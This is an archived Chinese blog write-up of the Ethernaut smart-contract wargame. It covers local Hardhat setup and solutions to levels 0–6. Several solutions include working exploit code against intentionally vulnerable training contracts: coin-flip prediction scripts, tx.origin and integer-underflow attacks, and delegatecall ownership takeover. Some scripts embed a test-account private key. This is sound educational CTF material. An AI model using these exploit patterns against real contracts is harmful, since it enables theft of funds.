---
title: 区块链学习笔记：Ethernaut刷题记录
author: Tover. L
blog_name: Tover's Blog
blog_url: https://tover.xyz/
source_url: https://tover.xyz/p/Ethernaut-note
published_at: '2023-09-18'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- writeup
- BlockChain
summary: 如题，持续更新中...
license: 版权归原作者所有
content_hash: sha256:735b26cf1f6f184c4d46535fbe84144ef1ef27d622f9f9981785269d5745c839
---

> **原文标题**：区块链学习笔记：Ethernaut刷题记录
> **作者 / 博客**：Tover. L（[Tover's Blog](https://tover.xyz/)）
> **原文链接**：<https://tover.xyz/p/Ethernaut-note>
> **发布日期**：2023-09-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

如题，想练练区块链的题目，网上找了一圈发现题目大多都不在Running，后来[@sh1k4ku](https://sh1k4ku.github.io/)推荐了[Ethernaut](https://ethernaut.openzeppelin.com/)，于是，开刷。

Ethernaut的题目都比较简单，适合入门食用。

篇幅上我打算把全部题目写成一篇，想看对应题目的话直接点TOC跳转即可，当然推荐一直往下读（

# 介绍篇

首先介绍一下区块链/以太坊的一些概念，下面一些内容参考了[@Van1sh](https://jayxv.github.io/)的[初探以太坊](https://jayxv.github.io/2021/12/22/%E5%8C%BA%E5%9D%97%E9%93%BE%E5%AD%A6%E4%B9%A0%E7%AC%94%E8%AE%B0%E4%B9%8B%E5%88%9D%E6%8E%A2%E4%BB%A5%E5%A4%AA%E5%9D%8A/)。

常见的区块链题目都会给出三个链接：RPC（Remote Procedure Call）、Faucet（水龙头/水管）和题目链接

- RPC：可以大概理解为链的提供者，我们需要链接上一个RPC后才可以在上面进行创建账户、部署合约、调用合约等操作。
- Faucet：可以理解为免费的提款机（水龙头就是源源不断有水流出的意思），通常把自己钱包的公钥输进去后就会给你打钱，以太坊中的很多操作都需要付Gas（燃料费，可以理解为手续费），所以创建账户后首先要记得去水龙头拿钱。

  但要注意如果用的是公共测试链的话需要一定拿钱门槛，而且给的还贼少，主链的话就不可能免费了，通常要用USD去换。
- 题目链接：用来部署题目、提交答案等，通常题目代码在这拿。

不过在Ethernaut上会有点不一样，一会细说，先把概念记住就好。

除了上面三个链接，我们还需要一个钱包（或者说一个账户），常用的是[MetaMask（小狐狸）](https://metamask.io/)，按照指引装上他的浏览器插件即可，装完后在上面创建一个新的账户，然后就可以进Ethernaut了。

## Ethernaut介绍

访问：https://ethernaut.openzeppelin.com/

如果你是第一次访问的话他会叫你设置网络（这个网络指的是RPC，不是互联网），如果你在配置过MetaMask中配置好网络的话点击“deploy”（部署）即可，如果看不懂的话暂时选它推荐的Sepolia即可，反正一会可以改的。（这里我没截到图，反正大概意思-）

PS：Sepolia是以太坊的一个公共测试链。

进去后点击右上角的设置，可以先把语言改了，然后如果刚才的网络没选好的话也可以在这里更改（不过好像只能选公共测试链）

![](./images/01.webp)

另外网络也可以在MetaMask里改，点击MetaMask插件左上角选择网络，打开测试网络然后选择你想要用的网络即可，这里就可以选私链

![](./images/02.webp)

最后稍微对应一下上面的三个概念，

首先RPC就是这里的网络，由于Ethernaut和MetaMask把连接的过程抽象成按钮点击，所以并不需要知道RPC的地址（链接），实在想知道的话可以在[Alchemy](https://www.alchemy.com/chain-connect)上查，比如Sepolia的话可以在[这里](https://www.alchemy.com/chain-connect/endpoints/rpc-sepolia-sepolia)查到：

- PRC URL：`https://rpc.sepolia.org`
- Chain ID：`11155111`
- Block Explorer：`https://sepolia.etherscan.io`，可以在这里查看该链上的区块（Block）信息

PS：如果你想脱离Ethernaut平台自己写脚本的话，以上信息是必须知道的。

然后是Faucet，如果用的是公共测试链，就需要自己去找Faucet，还是拿Sepolia做例子，可以在[这里](https://faucetlink.to/sepolia)找到一些比较多人用的水管，但我自己试了一下除了[testnet-faucet](https://testnet-faucet.com/sepolia/)（每小时可以拿0.001测试币），其他不是代理问题就是需要主链有0.001ETH（PS：主链起充200+RMB）

之前也试过[RockX](https://access.rockx.com/faucet-sepolia)，但用了一段时间后也说需要主链有币才能用，emmm，所以公链的水管就需要自己想办法了

如果是私链的话，都是自己搭的链，改个数字就好了吧（x），比如[自己本地搭Ethernaut](https://github.com/OpenZeppelin/ethernaut)的话会提供几个初始账户，里面各有10000 ETH。

最后题目链接就是刚才的平台。

# 搭建私链/Ethernaut平台

如刚才说的，公链测试币太难拿了，所以不如自己搭个私链，~~还不用怕在公链上乱搞被骂~~。

在这其实有几个选择，你可以

- 按[Ethernaut的GitHub](https://github.com/OpenZeppelin/ethernaut)上的指引搭建一个完整的本地平台，这个一会细说
- 也可以按Ethernaut的指引搭建好私链并部署好协议后，访问在线的Ethernaut平台，你可以认为Ethernaut平台只是一个前端，因为部署Ethernaut的时候会有各种坑，如果平台实在没建起来的话可以凑合用着在线的（不过链是自己的）
- 当然也可用[Geth](https://geth.ethereum.org/)、[Hardhat](https://hardhat.org/)等搭建自己的私链，MetaMask连上链后，访问Ethernaut，但是还要自己把题目部署上链，有点麻烦

下面马克一下我部署Ethernaut的过程

首先把项目克隆下来

```shell
git clone git@github.com:OpenZeppelin/ethernaut.git
cd ethernaut
```

然后你需要安装[NodeJS](https://nodejs.org/)，这里建议装16.x的版本，因为旧了会报错，新了也会报错。。。

比较推荐使用[NVM](https://github.com/nvm-sh/nvm)（我Windows的话是[NVM for Windows](https://github.com/coreybutler/nvm-windows)），Releases里下载安装后

```shell
nvm install 16
nvm use 16
```

即可，如无意外执行`nvm list`会显示（版本可能不一样）

![](./images/03.webp)

如果执行多次都没显示`(Currently using 64-bit executable)`的话，可能需要删除安装时填的那个`nodejs`，再执行`nvm use 16`，参考：[这里](https://stackoverflow.com/questions/47017812/nvm-use-does-not-switch-node-versions)

然后需要装`yarn`（`-g`是全局的意思，如果不想全局的话。。。自己解决吧-）

```shell
npm install yarn -g
```

然后就可以跟着GitHub上的指引安装，首先安装依赖

```shell
yarn install
```

开启私链（基于Hardhat，但不用自己另外装，上面已经装了）

```shell
yarn network
```

执行完后会打印出20个测试账户，里面各有10000 ETH，一会刷题可以使用这些账户，就不用折腾水管了

另外，这个窗口不能关闭，否则链就关了，所以下面命令需要另外开一个窗口

接着编译题目

```shell
yarn compile:contracts
```

打开`client/src/constants.js`，把`ACTIVE_NETWORK`设置为`NETWORKS.LOCAL`（有一行注释的，删掉注释即可）

另外`client/src/constants.js`行17的`url: "http://localhost"`改为`url: "http://127.0.0.1"`，不然一会部署题目可能会报`CONNECTION ERROR`，参考：[这里](https://stackoverflow.com/questions/68513645/error-connecting-to-localhost-after-npm-hardhat-run)

部署题目

```shell
yarn deploy:contracts
```

如无意外的话到这里私链就搭好了，如果不想继续弄下去的话可以在MetaMask中选择`Localhost 8545`的私链后访问在线的Ethernaut平台

接下来开启本地平台

```shell
yarn start:ethernaut
```

PS：当时我用18.x的NodeJS报`0308010C:digital envelope routines::unsupported`，降级为16.x后就没问题，参考：[这里](https://stackoverflow.com/questions/69692842/error-message-error0308010cdigital-envelope-routinesunsupported)

如无意外的话会弹到`http://localhost:3000/`，上面有一个和在线版一模一样的Ethernaut平台

接着打开MetaMask，网络选择`Localhost 8545`，然后导入账户，在刚才`yarn network`的列表中选一个私钥导入，到这里如果看到自己的1w ETH就算配置成功了

![](./images/04.webp)

下面开始~~愉快地~~刷题

PS：如果把`network`关闭再重启后，MetaMask上可能会出现`nonce`不对的情况，这时在MetaMask中：`设置 -> 高级 -> 清楚活动选项卡数据`清一下`nonce`即可，不过注意之前的交易记录会被清调，谨慎操作

# 00_Hello Ethernaut

点击开始进入第0关

上面有一些平台的指引，MetaMask刚才已经配置好了，接下来打开控制台：`Ctrl + Shift + i`或`F12`，然后转到`Console`，输`help()`可获得所有指令，可以都试试

点“生成新实例”开始游戏，会弹出MetaMask要求交手续费，点确认即可，然后

```shell
await contract.info()
// 'You will find what you need in info1().'

await contract.info1()
// 'Try info2(), but with "hello" as a parameter.'

await contract.info2('hello')
// 'The property infoNum holds the number of the next info method to call.'

(await contract.infoNum()).words[0]
// 42

await contract.info42()
// 'theMethodName is the name of the next method.'

await contract.theMethodName()
// 'The method name is method7123949.'

await contract.method7123949()
// 'If you know the password, submit it to authenticate().'

await contract.password()
// 'ethernaut0'

await contract.authenticate('ethernaut0')
```

执行`contract.authenticate('ethernaut0')`，需要交手续费，最后提交实例，也要手续费

PS：关于手续费，如果一个操作需要写入，则需要手续费，如果是只读则不用（好像需要运算的也要？

通过后可以获得本关的题目代码

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Instance {

  string public password;
  uint8 public infoNum = 42;
  string public theMethodName = 'The method name is method7123949.';
  bool private cleared = false;

  // constructor
  constructor(string memory _password) {
    password = _password;
  }

  function info() public pure returns (string memory) {
    return 'You will find what you need in info1().';
  }

  function info1() public pure returns (string memory) {
    return 'Try info2(), but with "hello" as a parameter.';
  }

  function info2(string memory param) public pure returns (string memory) {
    if(keccak256(abi.encodePacked(param)) == keccak256(abi.encodePacked('hello'))) {
      return 'The property infoNum holds the number of the next info method to call.';
    }
    return 'Wrong parameter.';
  }

  function info42() public pure returns (string memory) {
    return 'theMethodName is the name of the next method.';
  }

  function method7123949() public pure returns (string memory) {
    return 'If you know the password, submit it to authenticate().';
  }

  function authenticate(string memory passkey) public {
    if(keccak256(abi.encodePacked(passkey)) == keccak256(abi.encodePacked(password))) {
      cleared = true;
    }
  }

  function getCleared() public view returns (bool) {
    return cleared;
  }
}
```

# 01_Fallback

仔细看下面的合约代码.

通过这关你需要

1. 获得这个合约的所有权
2. 把他的余额减到0

这可能有帮助

- 如何通过与ABI互动发送ether
- 如何在ABI之外发送ether
- 转换 wei/ether 单位 (参见 `help()` 命令)
- Fallback 方法

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Fallback {

  mapping(address => uint) public contributions;
  address public owner;

  constructor() {
    owner = msg.sender;
    contributions[msg.sender] = 1000 * (1 ether);
  }

  modifier onlyOwner {
        require(
            msg.sender == owner,
            "caller is not the owner"
        );
        _;
    }

  function contribute() public payable {
    require(msg.value < 0.001 ether);
    contributions[msg.sender] += msg.value;
    if(contributions[msg.sender] > contributions[owner]) {
      owner = msg.sender;
    }
  }

  function getContribution() public view returns (uint) {
    return contributions[msg.sender];
  }

  function withdraw() public onlyOwner {
    payable(owner).transfer(address(this).balance);
  }

  receive() external payable {
    require(msg.value > 0 && contributions[msg.sender] > 0);
    owner = msg.sender;
  }
}
```

其实只要执行`receive`就可以获得所有权，但还要绕过里面的`require`

首先check一下`owner`，显然不是我

```js
owner = await contract.owner()
// '0x0165878A594ca255338adfa4d48449f69242Eb8F'
```

然后贡献点钱，绕过`receive`里的`contributions[msg.sender] > 0`，这里钱好像不能转太少，不然还是当作`0`，不懂solidity的小数机制（留坑），捐钱可以调用合约的`contribute`函数，捐多少钱可以通过输入`value`控制，其中`toWei`是把单位`ETH`转换为单位`Wei`，`toWei('0.0001')`就是我要转`0.0001 ETH`的意思，只是这里`value`接受的单位是`Wei`，所以要转

```js
await contract.contribute({value: toWei('0.0001')})
```

检查一下有没捐成功，刚才说了，因为会有一个小数的坑

```js
(await contract.getContribution()).words
// (3) [8011776, 1490116, empty]
```

不是空的，就是成功了

接下来调`receive`，参考了一下[`receive`函数的用法](https://blog.csdn.net/zyq55917/article/details/125471266)，对合约转账即可执行`receive`，比如用 `transfer()`、`send()` 或`call()`函数进行转账，这里我直接调用Ethernaut给我封装好的`contract.send`函数，输入要转的`Wei`数量即可

![](./images/05.webp)

```js
await contract.send(1)
```

然后再测一下所有权

```js
await contract.owner()
// '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266'
```

已经变成我了，提款然后提交实例即可

```js
await contract.withdraw()
```

# 02_Fallout

获得以下合约的所有权来完成这一关.

这可能有帮助

- Solidity Remix IDE

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

import 'openzeppelin-contracts-06/math/SafeMath.sol';

contract Fallout {

  using SafeMath for uint256;
  mapping (address => uint) allocations;
  address payable public owner;

  // constructor
  function Fal1out() public payable {
    owner = msg.sender;
    allocations[owner] = msg.value;
  }

  modifier onlyOwner {
	        require(
	            msg.sender == owner,
	            "caller is not the owner"
	        );
	        _;
	    }

  function allocate() public payable {
    allocations[msg.sender] = allocations[msg.sender].add(msg.value);
  }

  function sendAllocation(address payable allocator) public {
    require(allocations[allocator] > 0);
    allocator.transfer(allocations[allocator]);
  }

  function collectAllocations() public onlyOwner {
    msg.sender.transfer(address(this).balance);
  }

  function allocatorBalance(address allocator) public view returns (uint) {
    return allocations[allocator];
  }
}
```

先看看`owner`

```js
await contract.owner()
// '0x0000000000000000000000000000000000000000'
```

好家伙，构造函数是假的（真的应该是叫`constructor()`），凋一下`Fal1out()`获得控制权

```js
await contract.Fal1out()
await contract.owner()
// '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266'
```

然后提交即可

# 03_Coin Flip (*)

这是一个掷硬币的游戏，你需要连续的猜对结果。完成这一关，你需要通过你的超能力来连续猜对十次。

这可能能帮助到你

- 查看上面的帮助页面，[“Beyond the console”](https://ethernaut.openzeppelin.com/help) 部分

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract CoinFlip {

  uint256 public consecutiveWins;
  uint256 lastHash;
  uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;

  constructor() {
    consecutiveWins = 0;
  }

  function flip(bool _guess) public returns (bool) {
    uint256 blockValue = uint256(blockhash(block.number - 1));

    if (lastHash == blockValue) {
      revert();
    }

    lastHash = blockValue;
    uint256 coinFlip = blockValue / FACTOR;
    bool side = coinFlip == 1 ? true : false;

    if (side == _guess) {
      consecutiveWins++;
      return true;
    } else {
      consecutiveWins = 0;
      return false;
    }
  }
}
```

实际上是猜`blockValue`比`FACTOR`大（`true`）还是小（`false`），`blockValue`是上一块的哈希，是公共信息，所以可以本地获取`blockValue`然后自己和`FACTOR`比较得出`side`

这题我尝试用三种方法解，顺便学学环境

## JavaScript方法

合约里的`block.number`可以[通过JS的`web3.eth.blockNumber`获取](https://ethereum.stackexchange.com/questions/28192/using-web3-to-pull-block-hash-and-timestamp)，哈希可以通过`(await web3.eth.getBlock(blockNumber)).hash`计算，`FACTOR`是一常量，然后就可以算`side`了

首先把`FACTOR`定死

```js
const FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
```

然后算`side`并抛币

```js
var num = await web3.eth.getBlockNumber();
var blockValue = Number((await web3.eth.getBlock(num)).hash);
var side = blockValue >= FACTOR;
await contract.flip(side)
```

检查一下有没抛成功

```js
(await contract.consecutiveWins()).words[0]
// 1
```

重复10次即可。

### 绕过MetaMask调用

但是，如果你是在公链上搞这题的话会有一个问题，就是在获取`num`后，计算`side`、提交到`flip`和在MetaMask上点击都需要时间，如果这段时间内公链上有其他人插入了新的区块，那么合约里的`block.number`就会大于`num`，从而退化为随机猜测，所以需要节约获取`num`到提交成功所消耗的时间

其中比较耗时的是MetaMask的弹出到点击，这里介绍另一种调用合约函数的方法

以上的合约调用都是使用Ethernaut封装好的`contract`，其实还有更通用的合约调用方法，

注：如果需要对合约进行写入，则需要提交手续费，而且需要使用账户的私钥对这笔交易进行签名，请注意不要轻易地暴露自己账户的私钥！（我是测试户所以没问题）

首先获取这个合约的实例，需要知道这个合约的`ABI`和合约地址，这里直接调用`contract`获取即可，然后把常量和私钥定一下

```js
var contract2 = new web3.eth.Contract(contract.abi, contract.address);
const FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
const sk = 'ac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80';
```

同样，计算`side`

```js
var num = await web3.eth.getBlockNumber();
var blockValue = Number((await web3.eth.getBlock(num)).hash);
var side = blockValue >= FACTOR;
```

然后调用`flip`函数，这里会有点麻烦，首先获取`flip(side)`的编码（注意这个编码是带输入的）

```js
var functionEncode = await contract2.methods.flip(side).encodeABI();
```

然后需要自己填一些交易信息（之前是Ethernaut封装好的接口，所以可以省略这些信息，但这里要自己手动填）

```js
const tx = {
    gas: 300000,
    to: contract.address,
    data: functionEncode,
};
```

因为`flip`会更改`consecutiveWins`，所以需要用私钥签名

```js
var sign = await web3.eth.accounts.signTransaction(tx, sk);
```

最后发送这笔交易（不会弹出MetaMask，但还是要给钱的）

```js
var result = await web3.eth.sendSignedTransaction(sign.rawTransaction);
```

把全部合起来，重复10次，就是

```js
for (i=0; i<10; i++) {
    console.log(i);
    var nonce = await web3.eth.getTransactionCount(player, 'pending');
    var num = await web3.eth.getBlockNumber();
    var blockValue = Number((await web3.eth.getBlock(num)).hash);
    var side = blockValue >= FACTOR;
    var functionEncode = await contract2.methods.flip(side).encodeABI();
    const tx = {
        nonce: nonce,
        gas: 300000,
        to: contract.address,
        data: functionEncode,
    };
    var sign = await web3.eth.accounts.signTransaction(tx, sk);
    var result = await web3.eth.sendSignedTransaction(sign.rawTransaction);
}
```

然后再看看`consecutiveWins`

```js
(await contract.consecutiveWins()).words[0]
// 11
```

提交即可

PS：`.encodeABI()`的操作其实也可以用[`web3.eth.abi.encodeFunctionCall`](https://docs.web3js.org/api/web3-eth-abi/function/encodeFunctionCall)，不过会比较麻烦，需要自己填`ABI`

```js
var functionEncode = web3.eth.abi.encodeFunctionCall(
  {
    type: "function",
    name: "flip",
    inputs: [
      {
        type: "bool",
        name: "_guess",
      }
    ],
  },
  [side]
);
// '0x1d263f670000000000000000000000000000000000000000000000000000000000000000'
```

没输入的话可以直接[`web3.eth.abi.encodeFunctionSignature`](https://docs.web3js.org/api/web3-eth-abi/function/encodeFunctionSignature)（不过这里显然有输入）

```js
web3.eth.abi.encodeFunctionSignature('flip(bool)')
// '0x1d263f67'
```

还是原来的方便一点（

## Python方法

思路类似，只是写的代码不太一样。

首先需要先连接上Provider，要知道RPC的URL，就是`http://localhost:8545`

PS：关于RPC的信息，可以在MetaMask中：设置 -> 网络 -> 点击`Localhost 8545`查看，这里还可以获得链ID，后面会用到

![](./images/06.webp)

连接Provider

```python
from web3 import Web3, HTTPProvider
RPC_url = 'http://localhost:8545'
web3 = Web3(HTTPProvider(RPC_url))
state = web3.is_connected()
print(state)
if not state:
    exit(-1)
# True
```

连接账户（PS：记得不要轻易泄露自己的私钥，我这只是测试户），顺便看看余额，能打印出来就是成功连上了

```python
player = '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266'
sk = 'ac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80'
account = web3.eth.account.from_key(sk)
print(web3.eth.get_balance(player))
# 9999933250761801410840
```

连接合约，需要知道合约的`ABI`和合约地址，回到浏览器中

```js
JSON.stringify(contract.abi)
contract.address
```

记下结果，然后回到Python代码中

```python
import json
# JSON.stringify(contract.abi)
abi_json = '[{"inputs":[],"stateMutability":"nonpayable","type":"constructor"},{"inputs":[],"name":"consecutiveWins","outputs":[{"internalType":"uint256","name":"","type":"uint256"}],"stateMutability":"view","type":"function","constant":true,"signature":"0xe6f334d7"},{"inputs":[{"internalType":"bool","name":"_guess","type":"bool"}],"name":"flip","outputs":[{"internalType":"bool","name":"","type":"bool"}],"stateMutability":"nonpayable","type":"function","signature":"0x1d263f67"}]'
abi = json.loads(abi_json)
# contract.address
address = '0x94099942864EA81cCF197E9D71ac53310b1468D8'
contract2 = web3.eth.contract(abi=abi, address=address)
```

合约中只读函数直接调用即可，无需签名，下面调一下`public`变量`consecutiveWins`看看是否连接上

```python
print(contract2.functions.consecutiveWins().call())
# 0
```

`web3.py`中，获取`block.number`使用的是`web3.eth.block_number`，下面计算`side`

```python
FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968
num = web3.eth.block_number
blockValue = int(web3.eth.get_block(num).hash.hex(), 16)
side = blockValue >= FACTOR
```

类似地，调用`flip(side)`时先要获取其编码

```python
functionEncode = contract2.encodeABI(fn_name="flip", args=[side])
```

填写交易信息，`web3.py`需要的信息会复杂一点，还需要填`chainId`、`nonce`和`gasPrice`

- `chainId`上面已经获取了，填上`1337`即可
- `nonce`是一个递增的值，填`web3.eth.get_transaction_count(account.address)`即可，搞乱了后面修回来会很麻烦
- `gasPrice`是燃料费，私链的话随便填一下就好了，公链的话就要考虑很多东西，建议避开高峰期然后参考市场价填（北京时间的早上，美国那边的下班时间好像会便宜一点），填太低的话要等很久才能交易，填太高就费钱，可以[参考一下计费规则](https://cloud.tencent.com/developer/news/300211)

```python
chainId = int(1337)
nonce = int(web3.eth.get_transaction_count(account.address))
tx = {
    'chainId': chainId,
    'nonce': nonce,
    'gasPrice': int(5000000),
    'gas': int(50000),
    'value': int(0),
    'from': player,
    'to': address,
    'data': functionEncode,
}
```

对交易签名

```python
sign = web3.eth.account.sign_transaction(tx, sk)
```

发送交易

```python
hashTx = web3.eth.send_raw_transaction(sign.rawTransaction).hex()
result = web3.eth.wait_for_transaction_receipt(hashTx)
```

连着做10次的话就是

```python
from web3 import Web3, HTTPProvider
import json

chainId = int(1337)
RPC_url = 'http://localhost:8545'
web3 = Web3(HTTPProvider(RPC_url))

state = web3.is_connected()
print(state)
if not state:
    exit(-1)
player = '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266'
sk = 'ac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80'
account = web3.eth.account.from_key(sk)
print(web3.eth.get_balance(player))

# JSON.stringify(contract.abi)
abi_json = '[{"inputs":[],"stateMutability":"nonpayable","type":"constructor"},{"inputs":[],"name":"consecutiveWins","outputs":[{"internalType":"uint256","name":"","type":"uint256"}],"stateMutability":"view","type":"function","constant":true,"signature":"0xe6f334d7"},{"inputs":[{"internalType":"bool","name":"_guess","type":"bool"}],"name":"flip","outputs":[{"internalType":"bool","name":"","type":"bool"}],"stateMutability":"nonpayable","type":"function","signature":"0x1d263f67"}]'
abi = json.loads(abi_json)
# contract.address
address = '0x94099942864EA81cCF197E9D71ac53310b1468D8'
contract2 = web3.eth.contract(abi=abi, address=address)
print(contract2.functions.consecutiveWins().call())

FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968
for i in range(10):
    print('[Log] Doing: %d' % i)
    print('[Log] %d' % web3.eth.get_balance(player))
    nonce = int(web3.eth.get_transaction_count(account.address))
    print('[Log] nonce: %d' % nonce)
    num = web3.eth.block_number
    print('[Log] num: %d' % num)
    blockValue = int(web3.eth.get_block(num).hash.hex(), 16)
    side = blockValue >= FACTOR
    print('[Log] side: %s' % side)
    functionEncode = contract2.encodeABI(fn_name="flip", args=[side])
    tx = {
        'chainId': chainId,
        'nonce': nonce,
        'gasPrice': int(5000000),
        'gas': int(500000),
        'value': int(0),
        'from': player,
        'to': address,
        'data': functionEncode,
    }
    sign = web3.eth.account.sign_transaction(tx, sk)
    hashTx = web3.eth.send_raw_transaction(sign.rawTransaction).hex()
    print('[Log] Sending transaction ...')
    result = web3.eth.wait_for_transaction_receipt(hashTx)
    print(result)
    win = contract2.functions.consecutiveWins().call()
    print(win)
    print()
# 10
```

返回浏览器提交即可

### 坑

记一下之前在公链上搞踩过的坑，在调代码的时候，好像是签名了但交易没发出去或者发出去被中断时，因为交易没发出去，所以`web3.eth.get_transaction_count(account.address)`并没增加，但是不知道为啥实际上这个`nonce`已经被占用，导致报`replacement transaction underpriced`错误

手动增加`nonce`虽然没报错，但实际上因为前面交易没完成所以会一直在排队，增加到一定数量的话甚至会导致`queued cost`过高

正确的解决方法是，使用之前堵住的`nonce`，然后把`gasPrice`调高，用更高的`gasPrice`覆盖原来的交易，可以参考：[这里](https://blog.csdn.net/wahaha13168/article/details/82917911)

## Solidity方法

推荐使用在线的[Remix-IDE](http://remix.ethereum.org/)编写、编译、部署Solidity的代码。

首先新建个文件，比如我叫`hack.sol`，然后写上攻击代码

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// https://learnblockchain.cn/question/2206
interface CoinFlip {
  function consecutiveWins() external returns (uint256);
  function flip(bool) external returns (bool);
}

contract Hack {
  uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
  event Log(string);
  event Log(uint256);
  event Log(bool);

  address cf_addr = 0x94099942864EA81cCF197E9D71ac53310b1468D8;
  CoinFlip cf = CoinFlip(cf_addr);

  function flip() public {
    emit Log(block.number - 1);
    uint256 blockValue = uint256(blockhash(block.number - 1));
    emit Log(blockValue);

    uint256 coinFlip = blockValue / FACTOR;
    bool side = coinFlip == 1 ? true : false;
    emit Log(side);
    cf.flip(side);
    emit Log(cf.consecutiveWins());
  }

  function flipN(uint n) public {
    for (uint i=0; i<n; i++) {
      flip();
    }
  }

  constructor() {

  }
}
```

其中`interface CoinFlip`是题目合约的接口，用来调用题目的`CoinFlip`的函数，里面函数都要`external`，不然会报错，可以参考：[这里](https://learnblockchain.cn/question/2206)

`cf_addr`是题目合约地址，`flip()`就是算一次`side`然后提交到题目的`cf.flip(side)`，`flipN`就是做`n`次`flip()`，`Log`就是打log

保存后点Remix左边的编译器，选择0.8.0，然后编译

![](./images/07.webp)

PS：编译完后，同一个页面的下面可以复制这个合约的`ABI`和`Bytecode`，不过暂时没啥用

编译完后Remix左边点到部署页面，环境选MetaMask，在MetaMask里切换好账户和网络，合约选刚才的`hack.sol`，`GAS`啥的自己看着设就好，然后点击部署，交钱

![](./images/08.webp)

部署完成后下面“已部署的合约”中可以和这个合约交互

![](./images/09.webp)

先点个`flip`试试，交钱，然后Remix右下角那个区域会出现这个交易的信息，点开翻到`logs`，可以看到刚才`Log`对应的输出，比如最后一个是`Log(cf.consecutiveWins())`，可以看到输出显示`consecutiveWins`变成了`1`

![屏幕截图 2023-09-19 150005](Ethernaut-note/屏幕截图 2023-09-19 150005.png)

单测成功，但是后来在`flipN`中输大于等于`2`的`n`会报`Transaction reverted without a reason string`，不知道是不是异步的问题，留坑

手动按10次`flip`算了

PS：如果多的话还是需要在JS或Python中调用这个合约，算是一种不太方便的方法

# 04_Telephone

获得下面合约来完成这一关

这可能有用

- 参阅帮助页面,在 [“Beyond the console”](https://ethernaut.openzeppelin.com/help) 部分

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Telephone {

  address public owner;

  constructor() {
    owner = msg.sender;
  }

  function changeOwner(address _owner) public {
    if (tx.origin != msg.sender) {
      owner = _owner;
    }
  }
}
```

先看看`owner`

```js
await contract.owner()
// '0x8A791620dd6260079BF849Dc5567aDC3F2FdC318'
```

`tx.origin`是最初的调用者，`msg.sender`是上一级的调用者，如果在别的合约中调用`changeOwner`，则`tx.origin`是`player`，`msg.sender`是这个合约，造成`tx.origin`和`msg.sender`不一致，获得所有权，参考：[这里](https://cloud.tencent.com/developer/article/2152791)

攻击合约：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface Telephone {
  function owner() external;
  function changeOwner(address _owner) external;
}

contract Hack {
  address addr = 0x8aCd85898458400f7Db866d53FCFF6f0D49741FF;

  function hack() public {
    Telephone tp = Telephone(addr);
    tp.changeOwner(msg.sender);
  }

  constructor() {

  }
}
```

Remix部署，然后`hack`一下，再看看`owner`

```js
await contract.owner()
// '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266'
```

提交

提交后显示：

![](./images/10.webp)

比如[this](https://blog.ethereum.org/2016/06/24/security-alert-smart-contract-wallets-created-in-frontier-are-vulnerable-to-phishing-attacks/).

# 05_Token

这一关的目标是攻破下面这个基础 token 合约

你最开始有20个 token, 如果你通过某种方法可以增加你手中的 token 数量,你就可以通过这一关,当然越多越好

这可能有帮助:

- 什么是 odometer?

题目代码：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

contract Token {

  mapping(address => uint) balances;
  uint public totalSupply;

  constructor(uint _initialSupply) public {
    balances[msg.sender] = totalSupply = _initialSupply;
  }

  function transfer(address _to, uint _value) public returns (bool) {
    require(balances[msg.sender] - _value >= 0);
    balances[msg.sender] -= _value;
    balances[_to] += _value;
    return true;
  }

  function balanceOf(address _owner) public view returns (uint balance) {
    return balances[_owner];
  }
}
```

整数下溢，转走`21`块就好，首先看看余额

```js
(await contract.balanceOf(player)).words[0]
// 20
```

然后给一个虚构的`play2`转账`21`块

```js
play2 = '0x0000000000000000000000000000000000000000';
await contract.transfer(play2, 21);
```

再看看余额，发生了溢出

```js
(await contract.balanceOf(player)).words[0]
// 67108863
```

提交后：

![](./images/11.webp)

# 06_Delegation

这一关的目标是申明你对你创建实例的所有权.

这可能有帮助

- 仔细看solidity文档关于 `delegatecall` 的低级函数, 他怎么运行的, 他如何将操作委托给链上库, 以及他对执行的影响.
- Fallback 方法
- 方法 ID

题目代码；

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Delegate {

  address public owner;

  constructor(address _owner) {
    owner = _owner;
  }

  function pwn() public {
    owner = msg.sender;
  }
}

contract Delegation {

  address public owner;
  Delegate delegate;

  constructor(address _delegateAddress) {
    delegate = Delegate(_delegateAddress);
    owner = msg.sender;
  }

  fallback() external {
    (bool result,) = address(delegate).delegatecall(msg.data);
    if (result) {
      this;
    }
  }
}
```

直接看到`fallback`里有`delegatecall` （委托调用）

`delegatecall` 大概解释是，可以用来调用外部合约的方法，但是仅调用了外部合约的代码（code），所用的全局变量还是本合约中的变量，即可以调用外部代码修改本地变量，更多`delegatecall` 的解释可以参考：[这里](https://learnblockchain.cn/article/5372)

在这个题中，调用`Delegate`里的`pwn()`可以获得所有权，而`Delegation`中的`fallback`里可以使用`delegatecall`调用`Delegate`里的`pwn()`，按上面所说，只会执行`Delegate`的代码，变量的修改还是在`Delegation`，所以即可以获得`Delegation`的所有权

